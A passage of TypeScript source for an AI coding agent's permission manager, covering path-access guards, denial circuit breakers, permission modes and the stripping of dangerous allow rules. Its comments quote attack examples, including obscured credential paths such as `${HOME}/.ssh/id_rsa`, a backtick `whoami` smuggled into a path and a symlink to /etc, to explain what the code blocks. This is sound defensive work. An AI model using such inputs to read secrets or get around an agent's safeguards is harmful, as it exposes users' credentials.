      // don't re-pay the lstat/readlink walk per base (parity: the reference's
      // memoize(getPathsForPermissionCheck) for session-stable config paths). A
      // non-existent base resolves to null and is not cached, so the normalized
      // form above stays the only candidate for it.
      const real = resolveSessionStableBaseRealpath(base);
      if (real !== null && real !== base && contains(strip(real))) return true;
    }
    return false;
  }

  /**
   * Hard boundary for the tools' path guard: true only when a path is BOTH non-forbidden
   * AND inside the workspace (launch cwd or a user-granted root). Confines the agent to
   * its launch directory — reading elsewhere in $HOME (e.g. ~/dev/other-project), a
   * sibling, or a parent is denied unless the user granted it via /add-dir or an approved
   * out-of-workspace prompt. NOTE: callers that support user consent should prefer
   * classifyReadAccess() so a user-pointed out-of-workspace file can be approved.
   */
  isPathAllowed(filePath: string, cwd: string): boolean {
    const resolved = this.resolveForCheck(filePath, cwd);
    if (this.isForbiddenReadPath(resolved, cwd)) return false;
    // Also inspect every symlink hop, not just the final realpath, so a forbidden
    // intermediate target in a symlink chain cannot be laundered behind an
    // innocuous final file. When the path needed no symlink resolution the hop
    // walk is trivially [resolved] — pass it so the lstat chain is skipped.
    if (this.isForbiddenAtAnyHop(filePath, cwd, this.canonicalHopFastPath(filePath, cwd, resolved))) return false;
    // Scratchpad carve-out: a path inside the operator-configured scratchpad dir is
    // inside the agent's allowed read surface even when it sits outside the launch
    // workspace (parity: the reference's getScratchpadDir allowlist). Placed AFTER the
    // forbidden guards so a credential/system path can never be laundered through it.
    if (isScratchpadPath(resolved)) return true;
    // A shell-expansion / tilde-variant TOCTOU path is never silently auto-allowed
    // (it is kept literal here but rewritten by the shell at run time) — keep this
    // boundary consistent with classifyReadAccess, which gates it to a prompt.
    if (detectPathExpansionHazard(filePath)) return false;
    // A plain (non-traversal) read glob cannot be statically validated — a symlink
    // matched inside its expansion is never examined — so it is never silently
    // auto-allowed; the consent-aware classifyReadAccess gates it to a prompt.
    if (isUnvalidatableReadGlob(filePath)) return false;
    return this.isWithinWorkspace(resolved, cwd);
  }

  /**
   * Three-way read classification that drives the consent flow:
   *   'deny'   — forbidden (credential/system): never read, even with consent.
   *   'allow'  — inside the workspace (cwd or a granted root): read without prompting.
   *   'prompt' — outside the workspace but NOT forbidden: the user must consent. This is
   *              what lets a file the user explicitly points at (e.g. an image under
   *              /some/other/path) work, while a silent `cat ../../other/secret` is gated.
   *              On approval the caller should registerAllowedRoot(dirname(path)).
   */
  classifyReadAccess(filePath: string, cwd: string): 'allow' | 'deny' | 'prompt' {
    const resolved = this.resolveForCheck(filePath, cwd);
    if (this.isForbiddenReadPath(resolved, cwd)) return 'deny';
    // A forbidden target at ANY symlink hop (not only the final realpath) is a
    // hard deny — a chain cannot launder a credential/system path behind an
    // innocuous final file. A path that needed no symlink resolution skips the walk.
    if (this.isForbiddenAtAnyHop(filePath, cwd, this.canonicalHopFastPath(filePath, cwd, resolved))) return 'deny';
    // Scratchpad carve-out: a read inside the operator-configured scratchpad dir is
    // auto-allowed even outside the launch workspace (parity: the reference's getScratchpadDir
    // allowlist). AFTER the forbidden guards so a credential/system path still denies.
    if (isScratchpadPath(resolved)) return 'allow';
    // The plan file the engine registered (setPlanFile): where plan mode tells the model to write.
    if (this.isPlanFile(filePath, cwd)) return 'allow';
    // TOCTOU: a path carrying shell-expansion syntax ($/%/leading '=') or an
    // unsupported tilde variant (~user/~+/~-) is validated as a literal here but
    // rewritten by the shell at execution, so it can never be silently auto-allowed
    // even when it resolves inside the workspace — force a manual-approval prompt.
    // Mirrors the reference's pathValidation blanket-reject (pathValidation.ts L393-L436).
    if (detectPathExpansionHazard(filePath)) {
      // Deny-only guess BEFORE prompting (parity: the reference's checkDenyRuleForGuessedPath,
      // PowerShellTool/pathValidation.ts L984-L1008): strip the obscuring construct to a
      // best-effort literal and, if THAT resolves to a forbidden credential/system path,
      // DENY outright instead of merely prompting. Without this an obscured forbidden
      // path (`${HOME}/.ssh/id_rsa`, `` /x/`whoami`/../../.aws/credentials ``) downgrades
      // a hard deny to an "ask" — which an auto-allow session then silently grants (the
      // checkPathPermission auto-grant branch). A tilde-variant is excluded (the guess
      // for `~user` cannot be resolved to a concrete forbidden target) so it still
      // prompts. The guess is used ONLY to deny, never to allow.
      const guess = stripPathObscuring(filePath);
      if (guess && guess !== filePath) {
        const guessResolved = this.resolveForCheck(guess, cwd);
        if (this.isForbiddenReadPath(guessResolved) || this.isForbiddenAtAnyHop(guess, cwd)) {
          return 'deny';
        }
      }
      return 'prompt';
    }
    // Glob read paths cannot be statically validated (finding #15): the pre-glob
    // base is the only realpath'd segment, so a symlink matched inside the
    // expansion (e.g. `/project/[star]/passwd`, `/project/link → /etc`) is never
    // examined while the literal glob still prefix-matches the workspace. Force a
    // manual-approval prompt for a plain read glob; a traversal glob falls through
    // so its `..`-collapsed concrete target is validated against the workspace and
    // forbidden guards above. Parity: the reference's pathValidation.ts L1199-L1241.
    if (isUnvalidatableReadGlob(filePath)) return 'prompt';
    if (this.isWithinWorkspace(resolved, cwd)) return 'allow';
    // Edit-access-implies-read: an out-of-workspace path the user granted EDIT access
    // to (a `file_edit` allow rule) is readable without a separate read prompt — but
    // read-specific deny/ask rules already won inside {@link editAccessImpliesRead}.
    if (this.editAccessImpliesRead(filePath)) return 'allow';
    return 'prompt';
  }

  /**
   * The user-facing reason a path must be manually approved because it carries a
   * shell-expansion / tilde-variant TOCTOU hazard or is an unvalidatable read glob,
   * or `null` when the path is inert. Lets the permission UI explain WHY an
   * otherwise-valid-looking path was gated rather than mislabelling it "outside the
   * workspace".
   */
  pathExpansionHazardReason(filePath: string): string | null {
    const hazard = detectPathExpansionHazard(filePath);
    if (hazard) return pathExpansionHazardReason(hazard);
    if (isUnvalidatableReadGlob(filePath)) {
      return 'Glob patterns in read paths require manual approval — a symlink '
        + 'matched inside the glob expansion cannot be statically validated';
    }
    return null;
  }

  // -------------------------------------------------------------------------
  // Denial tracking & circuit breaker
  // -------------------------------------------------------------------------

  /**
   * Record a denied tool invocation so that repeat requests are auto-denied
   * without re-prompting the user.
   */
  trackDenial(toolName: string, input: Record<string, unknown>): void {
    const key = denialKey(toolName, input);
    this.deniedCommands.add(key);
  }

  /**
   * Check whether a given invocation has already been denied.
   */
  isDenied(toolName: string, input: Record<string, unknown>): boolean {
    const key = denialKey(toolName, input);
    return this.deniedCommands.has(key);
  }

  /**
   * Clear all tracked denials.
   */
  clearDenials(): void {
    this.deniedCommands.clear();
  }

  /**
   * Record a denial. Always advances the circuit-breaker counters; when a
   * `display` string is supplied it is ALSO appended (newest-first, bounded) to
   * the recency-ordered denial log so the user can later review exactly what was
   * blocked (mirrors the reference's getAutoModeDenials / AutoModeDenial store). This is
   * the single canonical denial recorder — do not add a parallel one. `source`
   * distinguishes a model/classifier block from a rule/hardline/mode deny.
   */
  recordDenial(
    display?: string,
    source: RecentDenial['source'] = 'rule',
    reason?: string,
    classifier?: RecentDenial['classifier'],
  ): void {
    this.consecutiveDenials++;
    this.totalDenials++;
    if (display !== undefined) {
      // A 'mode' denial's display is a prose description, not a command; everything
      // else is command-like, so classify it as a bash call for a best-effort risk
      // tier. Pure + deterministic (reuses the canonical bash classifier).
      const riskLevel =
        source === 'mode'
          ? undefined
          : classifyPermissionRisk('bash', { command: display }).riskLevel;
      this._recentDenials.unshift({
        display, source, reason, riskLevel, timestamp: Date.now(),
        ...(classifier !== undefined ? { classifier } : {}),
      });
      if (this._recentDenials.length > this.MAX_RECENT_DENIALS) {
        this._recentDenials.length = this.MAX_RECENT_DENIALS;
      }
    }
  }

  /**
   * Report WHY an elevated "auto"/autonomy permission mode is unavailable right now,
   * or `null` when it may be entered. Consumes this manager's live denial
   * circuit-breaker state ({@link shouldAbort}) and the caller-supplied settings /
   * model capability, delegating the precedence to the pure
   * {@link classifyAutoModeUnavailableReason}. The CLI uses this to show a one-shot
   * reason-tagged notification when the user tries to switch into auto mode.
   */
  autoModeUnavailableReason(
    opts: { disabledBySettings?: boolean; modelSupportsAutoMode?: boolean } = {},
  ): AutoModeUnavailableReason | null {
    return classifyAutoModeUnavailableReason({
      // The manager's OWN managed-policy bypass killswitch ({@link setDisableBypass})
      // is a settings-category block — fold it in so the manager self-reports a
      // `settings` reason without the caller having to re-derive it. An explicit
      // `disabledBySettings` from the caller still wins when passed.
      disabledBySettings: opts.disabledBySettings ?? this._disableBypass,
      circuitBroken: this.shouldAbort(),
      modelSupportsAutoMode: opts.modelSupportsAutoMode ?? true,
    });
  }

  /**
   * Record a successful permission grant.
   * Resets the consecutive denial counter.
   */
  recordSuccess(): void {
    this.consecutiveDenials = 0;
  }

  /**
   * Check whether the circuit breaker has tripped.
   * Returns true if too many consecutive or total denials have occurred,
   * indicating the agent should abort rather than keep trying.
   */
  shouldAbort(): boolean {
    return this.consecutiveDenials >= this.MAX_CONSECUTIVE || this.totalDenials >= this.MAX_TOTAL;
  }

  /**
   * Compose the user-facing circuit-breaker warning when the denial limit has been
   * hit, or `null` while the breaker is open. When the TOTAL limit is reached it
   * reports how many actions were blocked this session; otherwise it reports the
   * consecutive run. Both end with a prompt to review the transcript. This gives
   * the user an actionable sentence explaining WHY they are suddenly being asked to
   * review, instead of a bare `shouldAbort` boolean. Mirrors the reference's
   * denial-limit warning composition (utils/permissions/permissions.ts
   * L999-L1058): the total-limit message takes precedence over the consecutive one.
   * Pure read of the live counters — does not mutate or reset them.
   */
  denialLimitWarning(): string | null {
    if (!this.shouldAbort()) return null;
    if (this.totalDenials >= this.MAX_TOTAL) {
      return `${this.totalDenials} actions were blocked this session. Please review the transcript before continuing.`;
    }
    return `${this.consecutiveDenials} consecutive actions were blocked. Please review the transcript before continuing.`;
  }

  /**
   * Reset the circuit breaker counters.
   */
  resetCircuitBreaker(): void {
    this.consecutiveDenials = 0;
    this.totalDenials = 0;
  }

  // -------------------------------------------------------------------------
  // Rule management
  // -------------------------------------------------------------------------

  /**
   * Get the current permission mode.
   */
  getMode(): PermissionMode {
    return this.mode;
  }

  /**
   * Set the permission mode.
   * Returns true if the mode was set successfully, false if blocked by policy.
   */
  setMode(mode: PermissionMode): boolean {
    if (this._disableBypass && (mode === 'bypassPermissions' || mode === 'auto-allow')) {
      this.traceMutation(`Refused mode change to '${mode}' (blocked by managed policy)`);
      return false; // blocked by managed policy
    }
    // Entering plan mode from a non-plan mode: remember the prior mode so a later
    // exit can restore it. A plan→plan no-op must NOT overwrite the memory, and
    // switching to any explicit non-plan mode clears it (the caller chose the mode).
    if (mode === 'plan') {
      if (this.mode !== 'plan') this._prePlanMode = this.mode;
    } else {
      this._prePlanMode = undefined;
    }
    const prev = this.mode;
    this.applyMode(mode, 'setMode');
    // Include the external-facing mode label so an introspection trace shows how the
    // mode is surfaced to external/SDK consumers (toExternalPermissionMode).
    this.traceMutation(`Setting mode to '${mode}' (external: ${toExternalPermissionMode(mode)}) (was '${prev}')`);
    return true;
  }

  /**
   * Register (or clear, with `undefined`) the single listener notified on every
   * real permission-mode transition. Replaces any previously-registered listener —
   * there is exactly one observer, so mode-change auditing has a single wiring point
   * and cannot be double-counted. Parity: the reference's `permissionModeListener` register.
   */
  setModeChangeListener(listener: PermissionModeChangeListener | undefined): void {
    this._modeChangeListener = listener;
  }

  /**
   * Subscribe to decision-affecting permission-state changes — a rule add/remove,
   * a mode transition, or a read-root grant/revoke — so a consumer can RE-EVALUATE
   * a decision that is already in flight. Returns an unsubscribe function.
   *
   * This is the core primitive behind the reference's `recheckPermission()`: when the
   * rules change concurrently with an open permission prompt (the user adds an allow
   * rule elsewhere, a hook applies `updatedPermissions`, a `/permissions` edit lands),
   * the still-open request re-runs {@link check} and can resolve ITSELF — allow or
   * deny — rather than forcing the user to answer now-stale UI. Multi-subscriber by
   * design (several tool-call prompts can be open simultaneously); each caller gets
   * its own unsubscribe and must call it when its prompt settles.
   */
  onPermissionStateChanged(listener: () => void): () => void {
    this._permissionStateChangeListeners.add(listener);
    return () => { this._permissionStateChangeListeners.delete(listener); };
  }

  /**
   * Fire every {@link onPermissionStateChanged} subscriber. A no-op when none are
   * registered, so the hot mutation paths (bulk startup rule loads, per-call session
   * grants) allocate and iterate nothing unless a prompt is actually waiting on a
   * recheck. Each listener is invoked defensively — a throwing subscriber must never
   * abort the mutation that triggered it (mirrors {@link applyMode}'s guarded notify).
   */
  private notifyPermissionStateChanged(): void {
    if (this._permissionStateChangeListeners.size === 0) return;
    for (const listener of [...this._permissionStateChangeListeners]) {
      try { listener(); } catch { /* a listener fault must never break a mutation */ }
    }
  }

  /**
   * The ONE place that mutates {@link mode}. Every mutation path (constructor,
   * {@link setMode}, {@link exitPlanMode}'s fallback, {@link deserialize}) routes
   * through here so a change can never bypass the {@link _modeChangeListener}
   * notification. A no-op (`next === current`) neither assigns nor notifies — only a
   * genuine transition fires the listener, so default→bubble→default-style noise is
   * suppressed, mirroring the reference's `prevMode !== newMode` diff gate. The listener is
   * invoked defensively: a throwing listener must never leave `mode` unchanged or
   * abort the caller. Returns whether a real transition occurred.
   */
  private applyMode(next: PermissionMode, reason: string): boolean {
    const previousMode = this.mode;
    if (previousMode === next) return false;
    this.mode = next;
    // Transition-time context cleanup (parity: the reference's `transitionPermissionMode`,
    // getNextPermissionMode.ts L84-100): entering a MORE permissive mode strips any
    // dangerous code-execution `allow` rule so a broad interpreter grant obtained in
    // one mode (e.g. an `acceptEdits` session grant of `Bash(python:*)`) does not
    // silently compound once the user escalates to a blanket-approve mode. Load-time
    // untrusted-source stripping already guards committed rules; this closes the
    // runtime path where an in-session dangerous grant persists across an escalation.
    // Only runs on a genuine escalation INTO a permissive mode (not when leaving one,
    // and not on the `init` seed), so a steady-state mode keeps its rules untouched.
    if (reason !== 'init' &&
        isPermissivePermissionMode(next) && !isPermissivePermissionMode(previousMode)) {
      this.stripDangerousRulesOnEscalation(next);
    }
    // Leaving plan mode must tear down any active auto-mode-during-plan: deactivate the
    // realized state and restore the rules it temporarily stripped, so a subsequent mode
    // keeps its full rule set and the classifier-screening is not silently carried out
    // of plan. Parity: the reference's transitionPermissionMode plan→non-plan path running
    // restoreDangerousPermissions + setAutoModeActive(false).
    if (previousMode === 'plan' && next !== 'plan' && this._autoModeActiveDuringPlan) {
      this._autoModeActiveDuringPlan = false;
      this.restoreAutoModeStrippedRules();
      this.traceMutation(`Deactivated auto-mode-during-plan on leaving plan mode (→ '${next}')`);
    }
    if (this._modeChangeListener) {
      const change: PermissionModeChange = {
        previousMode,
        mode: next,
        previousExternalMode: toExternalPermissionMode(previousMode),
        externalMode: toExternalPermissionMode(next),
        reason,
      };
      try {
        this._modeChangeListener(change);
      } catch {
        /* a listener failure must never break a privilege transition */
      }
    }
    // A mode transition changes what is auto-allowed/denied — let any pending recheck
    // re-evaluate an open prompt (e.g. a Shift+Tab into acceptEdits resolves a waiting
    // edit prompt). Parity: recheckPermission re-runs on mode change too.
    this.notifyPermissionStateChanged();
    return true;
  }

  /**
   * The permission mode captured when plan mode was entered, or undefined if not
   * in plan mode / none captured (the reference's ToolPermissionContext.prePlanMode).
   */
  getPrePlanMode(): PermissionMode | undefined {
    return this._prePlanMode;
  }

  /**
   * Leave plan mode, restoring the permission mode that was active before plan was
   * entered (the reference's ExitPlanMode prePlanMode restore). When not currently in
   * plan mode this is a no-op that returns the current mode. The restore is routed
   * through {@link setMode} so managed policy still applies — if the captured mode
   * was a bypass mode now forbidden by a killswitch, it falls back to 'ask'. When
   * no prior mode was captured it also falls back to 'ask'. Returns the new mode.
   */
  exitPlanMode(): PermissionMode {
    if (this.mode !== 'plan') return this.mode;
    const restore = this._prePlanMode ?? 'ask';
    this._prePlanMode = undefined;
    if (!this.setMode(restore)) {
      this.applyMode('ask', 'exitPlanMode');
    }
    return this.mode;
  }

  /**
   * Enable or disable the bypass-permissions guard.
   * When enabled, setMode() rejects 'bypassPermissions' and 'auto-allow'.
   *
   * `reason` is an optional human-readable explanation stored for the operator
   * (surfaced via {@link disableBypassReason} and, through
   * {@link autoModeUnavailableReason}, the Shift+Tab/auto-mode notification). It is
   * recorded only when disabling and cleared when re-enabling, so a stale reason
   * never lingers once the guard is lifted. Mirrors the reference's reason-differentiated
   * auto-mode-unavailable wording (settings vs circuit-breaker vs org-allowlist).
   */
  setDisableBypass(disable: boolean, reason?: string): void {
    this._disableBypass = disable;
    this._disableBypassReason = disable ? reason : undefined;
  }

  /**
   * Check whether bypass is disabled by managed policy.
   */
  isDisableBypass(): boolean {
    return this._disableBypass;
  }

  /**
   * The human-readable reason bypass/auto-allow is blocked, or `undefined` when
   * bypass is permitted (or was disabled without a reason). Lets `/permissions`
   * and the Shift+Tab message explain WHY auto-allow cannot be entered instead of
   * showing a bare `bypassDisabled` boolean the operator cannot act on. Parity:
   * the reference's `getAutoModeUnavailableNotification(reason)`.
   */
  disableBypassReason(): string | undefined {
    return this._disableBypassReason;
  }

  /**
   * Mark whether bypass-permissions mode was available when the session started
   * (the reference's `isBypassPermissionsModeAvailable`). The CLI sets this from a launch
   * flag; when true, a `plan`-mode run inherits bypass semantics in {@link check}.
   */
  setBypassModeAvailable(available: boolean): void {
    this._bypassModeAvailable = available;
  }

  /**
   * Whether bypass-permissions mode is available for this session (gates plan-mode
   * bypass inheritance). Mirrors the reference's ToolPermissionContext field.
   */
  isBypassModeAvailable(): boolean {
    return this._bypassModeAvailable;
  }

  /**
   * Get the current rule list.
   */
  getRules(): PermissionRule[] {
    return [...this.rules];
  }

  /**
   * Whether a rule can be edited/removed by the user. A rule loaded from managed/
   * enterprise policy ({@link isManagedPermissionSource}) is read-only; every other
   * source is user-editable. Lets a rule-management UI disable edit/delete and show
   * {@link ruleReadOnlyNotice} for locked rules. Parity: the reference's PermissionRuleList
   * policy-rule lockdown.
   */
  isRuleEditable(rule: PermissionRule): boolean {
    return !isManagedPermissionSource(rule.source);
  }

  /**
   * The read-only detail notice for a managed/policy rule, or `null` when the rule
   * is user-editable. Delegates to the pure {@link managedRuleReadOnlyNotice}.
   */
  ruleReadOnlyNotice(rule: PermissionRule): string | null {
    return managedRuleReadOnlyNotice(rule.source);
  }

  /**
   * Add a rule. It is prepended so that later-added rules take priority.
   * Under the managed-rules-only lockdown, a non-`policySettings` rule is refused
   * (a runtime session/CLI grant cannot bypass managed policy).
   */
  addRule(rule: PermissionRule): void {
    if (this._managedRulesOnly && !isManagedPermissionSource(rule.source)) {
      this.traceMutation(`Refused ${rule.action} rule (managed-rules-only lockdown): ${describeRule(rule)}`);
      return;
    }
    // Reject a bash ALLOW rule whose pattern bakes in a shell-DYNAMIC construct
    // ($(...), backtick, ${...}, $VAR, or a backslash path fragment): such a token
    // makes a persisted allow match MORE/different commands than the user saw, so it
    // must never become a reusable grant (parity: the reference's staticPrefix sanitization
    // of dynamic args before emitting a persistent prefix rule). Deny/ask rules are
    // unaffected — a dynamic token there only widens what is BLOCKED/PROMPTED, which
    // is not a privilege-escalation hazard.
    if (rule.action === 'allow' && normalizeToolName(rule.tool) === 'bash') {
      const dyn = dynamicAllowPatternToken(rule.pattern);
      if (dyn) {
        this.traceMutation(`Refused bash allow rule with a dynamic ${dyn} token (would over-match): ${describeRule(rule)}`);
        return;
      }
    }
    // Dedup: skip a rule already present under a normalized identity (so a legacy/
    // alias tool name — e.g. `Bash` — is recognized as the same rule as `bash`),
    // mirroring the reference's normalized-Set dedup in addPermissionRulesToSettings
    // (permissionsLoader.ts L244-L285). Prevents duplicate grants accumulating
    // across repeated "always allow" clicks or applyPermissionUpdate re-runs.
    const key = this.ruleDedupKey(rule);
    if (this.rules.some(r => this.ruleDedupKey(r) === key)) return;
    this.rules.unshift(rule);
    this.traceMutation(`Adding ${rule.action} rule: ${describeRule(rule)}`);
    // A new rule can flip an open prompt's decision (e.g. an allow rule the user just
    // added elsewhere) — let any pending recheck re-evaluate. Parity: recheckPermission.
    this.notifyPermissionStateChanged();
  }

  /**
   * Stable identity key for {@link addRule} dedup: the canonical rule-value string
   * (tool name normalized via {@link normalizeToolName} + paren-escaped pattern, so a
   * legacy alias matches its canonical form) plus action, source tier, and any
   * structured paramPattern. Two rules with the same key are duplicates.
   */
  private ruleDedupKey(rule: PermissionRule): string {
    const value = permissionRuleValueToString({ toolName: normalizeToolName(rule.tool), ruleContent: rule.pattern });
    const param = rule.paramPattern
      ? JSON.stringify(Object.keys(rule.paramPattern).sort().map(k => [k, rule.paramPattern![k]]))
      : '';
    return `${value}\0${rule.action}\0${rule.source ?? ''}\0${param}`;
  }

  /**
   * Does an EXPLICIT deny apply to this call — a previously-recorded denial, or
   * a matching rule (first match wins, like check()) whose action is 'deny'?
   *
   * Unlike check(), this deliberately ignores mode-level decisions
   * ('deny-all' / default 'ask'). Read-only tools are safe by
   * design and must keep running under those modes (detached mode defaults to
   * 'deny-all' yet relies on read-only tools), so the read-only path uses this
   * to honor only a rule/denial the user set explicitly — closing the gap where
   * an explicit `{tool:'grep', action:'deny'}` rule was silently bypassed.
   */
  /**
   * Match a rule's tool field against a tool name, supporting glob/prefix
   * wildcards (e.g. `github:*` to scope a rule to one MCP server) in addition to
   * exact names and `*`. Lets allow/deny rules target a namespace without the
   * over-broad `{tool:'*'}` grant.
   */
  private toolNameMatches(ruleTool: string, toolName: string): boolean {
    // Canonicalize legacy/cross-framework names (e.g. a `Bash`/`Edit` rule
    // imported from a reference settings file matches AMI's `bash`/`file_edit`).
    const rt = normalizeToolName(ruleTool);
    if (rt === '*' || rt === toolName) return true;
    if (rt.includes('*') && matchPattern(rt, toolName)) return true;
    // MCP server-level rule: a rule naming only the server (`mcp__server`) matches
    // EVERY tool from that server (`mcp__server__tool1`, `mcp__server__tool2`, …),
    // exactly like the explicit `mcp__server__*` form (already handled by the glob
    // branch above). A bare `mcp__server` carries no wildcard, so without this it
    // would match nothing. Mirrors the reference's toolMatchesRule MCP special-case
    // (utils/permissions/permissions.ts): rule-info toolName undefined/`*` + same
    // server ⇒ match.
    const ruleInfo = mcpInfoFromString(rt);
    const toolInfo = mcpInfoFromString(toolName);
    return (
      ruleInfo !== null &&
      toolInfo !== null &&
      (ruleInfo.toolName === undefined || ruleInfo.toolName === '*') &&
      ruleInfo.serverName === toolInfo.serverName
    );
  }

  /** Coerce a persisted paramPattern into a validated Record<string,string>,
   *  dropping non-string values (a malformed {"model":123} must not load as a
   *  rule that matches nothing-or-everything). Returns undefined if nothing valid. */
  private sanitizeParamPattern(raw: unknown): Record<string, string> | undefined {
    if (!raw || typeof raw !== 'object' || Array.isArray(raw)) return undefined;
    const entries = Object.entries(raw as Record<string, unknown>);
    if (entries.length === 0) return undefined;
    // Strict: if ANY value is non-string the pattern is malformed. Keeping only
    // the valid subset would silently widen the rule (fewer constraints → more
    // matches), so reject the whole thing (loadRules then skips the rule).
    const out: Record<string, string> = {};
    for (const [k, v] of entries) {
      if (typeof v !== 'string') return undefined;
      out[k] = v;
    }
    return out;
  }

  /**
   * True when a bash `allow` rule's content is an over-broad code-execution
   * prefix (interpreter / package-runner / shell — see dangerous-code-exec.ts).
   * Such a rule grants arbitrary code execution and is downgraded to a prompt in
   * the rule-evaluated modes by check(). A narrow/specific rule returns false.
   */
  private isDangerousCodeExecAllow(rule: PermissionRule): boolean {
    return rule.action === 'allow' && normalizeToolName(rule.tool) === 'bash' &&
      isDangerousCodeExecPrefix(rule.pattern);
  }

  /**
   * The code-execution allow rule (if any) that matched this bash command and
   * caused check()'s allow→ask downgrade — used by deriveDecisionReason to
   * attribute the 'ask' verdict. `isDangerousCodeExecAllow` already constrains the
   * rule to `allow` + bash + a non-empty dangerous prefix, so `rule.pattern` is
   * defined for any candidate.
   */
  private matchingCodeExecAllowRule(
    input: Record<string, unknown>,
    command: string,
  ): PermissionRule | undefined {
    for (const rule of this.rules) {
      if (rule.action !== 'allow' || !this.isDangerousCodeExecAllow(rule)) continue;
      if (rule.paramPattern && !this.paramMatches(rule.paramPattern, input)) continue;
      if (matchBashPattern(rule.pattern!, command, 'allow')) return rule;
    }
    return undefined;
  }

  /**
   * Introspection: the active `allow` rules whose content is an over-broad
   * code-execution prefix and that check() therefore downgrades to a prompt in
   * `ask` / `acceptEdits` modes. Lets a UI / diagnostic surface explain which
   * user rules are being treated as code-execution escape hatches rather than
   * silent auto-approvals. Mirrors the reference's `findDangerousClassifierPermissions`.
   */
  getDangerousCodeExecAllowRules(): PermissionRule[] {
    return this.rules.filter(r => this.isDangerousCodeExecAllow(r));
  }

  /**
   * Remove dangerous code-exec `allow` rules that originate from an UNTRUSTED,
   * shared/committable settings tier ({@link isSharedSettingSource} minus the
   * enterprise-managed `policySettings` tier, which is admin-owned and trusted) and
   * record them in {@link strippedDangerousRules}. A committed `.ami/permissions.json`
   * (or a slash-command's frontmatter) is attacker-PR-able, so a broad interpreter
   * grant it carries must never silently widen auto-approval — the check() code-exec
   * downgrade only moves such a rule to a prompt, whereas a hostile project rule
   * should not exist at all. Personal tiers (user/local/cliArg/session) and an
   * untagged rule are the user's own and are left intact. Returns the newly
   * stripped rules. Parity: the reference's dangerous-rule stripping into
   * `ToolPermissionContext.strippedDangerousRules`.
   */
  private stripDangerousRulesFromUntrustedSources(): PermissionRule[] {
    const stripped: PermissionRule[] = [];
    this.rules = this.rules.filter(r => {
      const untrustedShared = isSharedSettingSource(r.source) && !isManagedPermissionSource(r.source);
      if (untrustedShared && this.isDangerousCodeExecAllow(r)) {
        stripped.push(r);
        return false;
      }
      return true;
    });
    if (stripped.length > 0) {
      this.strippedDangerousRules.push(...stripped);
      for (const r of stripped) {
        this.traceMutation(`Stripped dangerous code-execution allow rule from an untrusted source: ${describeRule(r)}`);
      }
    }
    return stripped;
  }

  /**
   * Transition-time cleanup invoked by {@link applyMode} on escalation INTO a
   * permissive mode: drop every dangerous code-execution `allow` rule (regardless of
   * source tier) so a broad interpreter grant cannot compound with a blanket-approve
   * mode. Unlike {@link stripDangerousRulesFromUntrustedSources} (load-time, shared
   * untrusted tiers only), this fires at runtime on the actual escalation and also
   * covers an in-session grant. Stripped rules are recorded in
   * {@link strippedDangerousRules} for introspection and each is traced. Returns the
   * rules removed. Parity: the reference's `transitionPermissionMode` dangerous-permission
   * cleanup (getNextPermissionMode.ts L84-100).
   */
  private stripDangerousRulesOnEscalation(enteringMode: PermissionMode): PermissionRule[] {
    const stripped: PermissionRule[] = [];
    this.rules = this.rules.filter(r => {
      if (this.isDangerousCodeExecAllow(r)) {
        stripped.push(r);
        return false;
      }
      return true;
    });
    if (stripped.length > 0) {
      this.strippedDangerousRules.push(...stripped);
      for (const r of stripped) {
        this.traceMutation(`Stripped dangerous code-execution allow rule on escalation to '${enteringMode}': ${describeRule(r)}`);
      }
    }
    return stripped;
  }

  /**
   * Introspection: dangerous code-exec `allow` rules that were stripped from
   * untrusted shared settings tiers at load time ({@link stripDangerousRulesFromUntrustedSources}).
   * Lets a diagnostic / UI report WHICH committable rules were refused and why.
   */
  getStrippedDangerousRules(): PermissionRule[] {
    return [...this.strippedDangerousRules];
  }

  /**
   * Temporarily strip EVERY dangerous code-exec `allow` rule (any tier) to activate
   * auto-mode-during-plan, stashing them in {@link _autoModeStrippedRules} so they can
   * be restored verbatim when auto mode is deactivated. Unlike
   * {@link stripDangerousRulesOnEscalation} (permanent, recorded in
   * {@link strippedDangerousRules}), this is a REVERSIBLE strip: while auto mode runs
   * the classifier must not be bypassed by a prefix-rule allow, but leaving auto mode
   * puts the user's rules back. Idempotent-safe — a re-strip (settings re-sync while
   * already active) just captures any newly re-added disk rules. Parity: the reference's
   * stripDangerousPermissionsForAutoMode (permissionSetup.ts).
   */
  private stripDangerousRulesForAutoMode(): PermissionRule[] {
    const stripped: PermissionRule[] = [];
    this.rules = this.rules.filter(r => {
      if (this.isDangerousCodeExecAllow(r)) {
        stripped.push(r);
        return false;
      }
      return true;
    });
    if (stripped.length > 0) {
      this._autoModeStrippedRules.push(...stripped);
      for (const r of stripped) {
        this.traceMutation(`Stripped dangerous code-execution allow rule for auto-mode-during-plan: ${describeRule(r)}`);
      }
      this._memo?.clear();
      this.notifyPermissionStateChanged();
    }
    return stripped;
  }

  /**
   * Restore the rules previously stripped by {@link stripDangerousRulesForAutoMode}
   * (auto-mode deactivation, or leaving plan mode). Re-appends the stash and clears
   * it. A no-op (preserving ref-equality of {@link rules}) when nothing is stashed.
   * Parity: the reference's restoreDangerousPermissions (permissionSetup.ts) replaying
   * strippedDangerousRules back as `addRules`.
   */
  private restoreAutoModeStrippedRules(): PermissionRule[] {
    if (this._autoModeStrippedRules.length === 0) return [];
    const restored = [...this._autoModeStrippedRules];
    this._autoModeStrippedRules = [];
    this.rules.push(...restored);
    for (const r of restored) {
      this.traceMutation(`Restored auto-mode-stripped rule on auto-mode deactivation: ${describeRule(r)}`);
    }
    this._memo?.clear();
    this.notifyPermissionStateChanged();
    return restored;
  }

  /**
   * Reconcile auto-mode-during-plan state against the on-disk setting after a
   * permission-context rebuild (a settings change). Compares the DESIRED state
   * ({@link _useAutoModeDuringPlan}, re-read from disk by {@link loadTieredRules})
   * against the REALIZED state ({@link _autoModeActiveDuringPlan}) and
   * activates/deactivates auto mode — stripping or restoring dangerous code-exec
   * rules — so toggling `useAutoModeDuringPlan` mid-plan takes effect immediately.
   *
   * No-op when NOT in plan mode (auto-during-plan only applies while planning), and —
   * mirroring the reference's entry-time exclusion — never activates when plan mode was
   * entered from `bypassPermissions` (a dangerous mode must not silently gain the
   * classifier). When the desire is unchanged and auto is already active, it RE-STRIPS,
   * because {@link syncRulesFromDisk} re-adds disk rules (including a trusted-tier
   * `Bash(python:*)`) that must not reopen a classifier bypass. Returns a structured
   * summary of what changed for introspection. Parity: the reference's transitionPlanAutoMode
   * (permissionSetup.ts), called from applySettingsChange (applySettingsChange.ts:L68).
   */
  transitionPlanAutoMode(): { activated?: boolean; deactivated?: boolean; restripped?: boolean } {
    if (this.mode !== 'plan') return {};
